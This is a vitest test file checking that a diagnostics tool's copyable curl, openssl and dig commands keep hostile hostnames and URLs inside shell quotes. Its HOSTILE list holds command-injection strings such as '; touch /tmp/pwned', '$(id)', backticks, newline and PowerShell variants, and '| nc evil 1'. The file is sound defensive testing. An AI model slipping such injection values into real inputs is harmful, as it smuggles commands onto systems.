/* Security: copyable curl/openssl/dig commands must keep hostile hosts, URLs and origins inside quotes. */
import { describe, expect, it } from "vitest";
import { cacheCompressCommands, corsCommands, dnsCommands, hostOf, httpCommands, shellQuote, tlsCommands } from "../diagnose/commands";

const HOSTILE = [
  "example.com; touch /tmp/pwned",
  "example.com && id",
  "example.com | nc evil 1",
  "$(touch /tmp/pwned).example.com",
  "`id`.example.com",
  "example.com\ntouch /tmp/pwned",
  "https://a.com/'; touch /tmp/pwned; echo '",
  "https://a.com/$(id)",
  "example.com' || touch /tmp/pwned || '",
  'example.com"; touch pwned; "',
  "a.com\u2019; Remove-Item x; \u2019",
];

/** Removes all single-quoted spans (POSIX `'\''` form included); what remains must hold no hostile token. */
function outsideQuotes(cmd: string): string {
  return cmd.replace(/'(?:[^']|'\\'')*'/g, "''");
}

describe("copyable commands are shell-safe", () => {
  for (const h of HOSTILE) {
    it(`keeps ${JSON.stringify(h)} quoted`, () => {
      const all = [...httpCommands(h), ...tlsCommands(h), ...dnsCommands(h), ...cacheCompressCommands(h), ...corsCommands(h, h)];
      for (const c of all) {
        const bare = outsideQuotes(c.command.replace(/'\u2019/g, "'"));
        expect(bare, c.command).not.toMatch(/touch|Remove-Item|pwned|\bid\b|nc evil|\$\(|`|\n/);
        expect(c.command, c.command).not.toMatch(/\n/);
      }
    });
  }
  it("hostOf drops control characters", () => {
    expect(hostOf("exa\nmple.com/x")).toBe("example.com");
  });
  it("shellQuote escapes single quotes", () => {
    expect(shellQuote("a'b")).toBe("'a'\\''b'");
  });
});
